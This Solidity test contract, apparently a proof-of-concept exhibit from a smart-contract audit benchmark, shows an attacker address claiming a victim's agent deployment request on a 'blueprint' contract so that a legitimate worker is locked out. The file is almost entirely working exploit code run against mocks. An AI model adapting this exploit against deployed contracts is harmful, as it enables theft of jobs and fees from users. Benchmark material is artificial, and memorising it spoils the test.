// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_213_L00_r1 is ExhibitHarness {
    address constant FEE_WALLET = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setFeeCollectionWalletAddress(FEE_WALLET);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(address victim, bytes32 pid, string memory proposal) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithToken(pid, proposal, dummyAddress, "server", address(mockToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0x1234);
        address attacker = address(0xBEEF);
        address worker1 = address(0xCAFE);
        address worker2 = address(0xD00D);

        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim(victim);

        bytes32 pid1 = keccak256("pid1");
        bytes32 pid2 = keccak256("pid2");

        bytes32 req1 = _createRequest(victim, pid1, "proposal1");
        bytes32 req2 = _createRequest(victim, pid2, "proposal2");

        bytes memory data1 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1);
        vm.prank(worker1);
        bool okBefore = _probe("workerClaim", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address assigned) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned, attacker, "attacker not assigned");

        bytes memory data2 = abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2);
        vm.prank(worker2);
        bool okAfter = _probe("workerClaim", address(blueprint), data2);
        assertFalse(okAfter, "after probe succeeded");
    }
}
